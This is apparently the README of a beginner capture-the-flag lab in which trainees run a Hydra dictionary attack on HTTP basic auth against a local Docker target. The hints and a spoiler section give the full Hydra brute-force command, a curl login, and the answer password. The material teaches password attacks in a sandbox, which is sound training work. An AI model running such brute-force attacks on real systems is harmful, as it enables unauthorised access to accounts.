# Dictionary Attack

![easy](https://img.shields.io/badge/difficulty-easy-3fb950) ![category](https://img.shields.io/badge/category-basics-1f6feb)

HTTP basic-auth dictionary attack against a trainee portal using Hydra.

---

## Quick start

```bash
docker compose up -d          # start the lab
docker compose exec toolbox bash   # get your attack shell
```

From your host the target is exposed on:

- <http://localhost:8080>  (container port `8080`)

From inside the toolbox use the hostname `lab`, e.g. `curl http://lab:8080/`.

When you're done:

```bash
docker compose down -v
```

## Objectives

- Run a bounded HTTP dictionary attack.
- Confirm success by fetching the flag page.

## Tasks

1. Attack http://lab:8080 as user trainee.
2. Submit CR{***REDACTED***}.

## Success criteria

- Recover spring2026 and submit CR{***REDACTED***}.

## Tools

`hydra`, `curl`

All of these are preinstalled in the toolbox image unless noted in
[docs/TOOLBOX.md](../../docs/TOOLBOX.md).

## Hints

<details><summary>Hint 1</summary>

Username is trainee.

</details>

<details><summary>Hint 2</summary>

Use passwords.txt only.

</details>

<details><summary>Hint 3</summary>

hydra -l trainee -P passwords.txt lab http-get / -s 8080

</details>

<details><summary>Hint 4</summary>

curl -u trainee:<password> http://lab:8080/

</details>

## Submitting your flag

Flags are **not** stored in this repo in plaintext. Check your answer:

```bash
./verify.sh 'CR{your_answer_here}'
```

<details><summary><b>Spoiler:</b> solution approach (click to reveal)</summary>

```
hydra -l trainee -P /challenges/basics-dict-attack/passwords.txt lab http-get / -s 8080
```

</details>

---

<sub>Lab ID: `basics-dict-attack` · Part of the [CyberRange](https://github.com/) lab collection.</sub>
